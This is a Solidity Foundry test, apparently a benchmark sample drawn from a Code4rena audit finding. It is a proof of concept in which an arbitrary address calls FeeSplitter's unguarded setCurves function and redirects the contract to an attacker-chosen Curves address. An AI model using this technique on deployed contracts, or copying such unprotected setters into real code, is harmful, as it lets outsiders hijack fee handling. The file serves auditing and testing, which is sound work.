// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2024-01-curves__H4
// Bug: FeeSplitter.setCurves is public with no access control, so anyone can retarget the
//      FeeSplitter to an arbitrary Curves address.
// Test: a non-owner attacker calls setCurves and FeeSplitter.curves() points at the attacker's address.
pragma solidity 0.8.7;

import {Vm} from "forge-std/Vm.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {FeeSplitter, Curves} from "../../contracts/code4rena/2024-01-curves/H4_Security/FeeSplitter.sol";

contract FeeSplitterPocTest is StdAssertions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    FeeSplitter splitter;
    address deployer = address(0xA11CE);
    address attacker = address(0xBAD);
    address maliciousCurves = address(0xDEAD);

    function setUp() public {
        vm.prank(deployer);
        splitter = new FeeSplitter();
    }

    function test_setCurves_anyoneCanRetarget() public {
        assertEq(address(splitter.curves()), address(0), "curves starts unset");
        vm.prank(attacker);
        splitter.setCurves(Curves(maliciousCurves));
        assertEq(address(splitter.curves()), maliciousCurves, "attacker retargeted FeeSplitter.curves");
    }
}
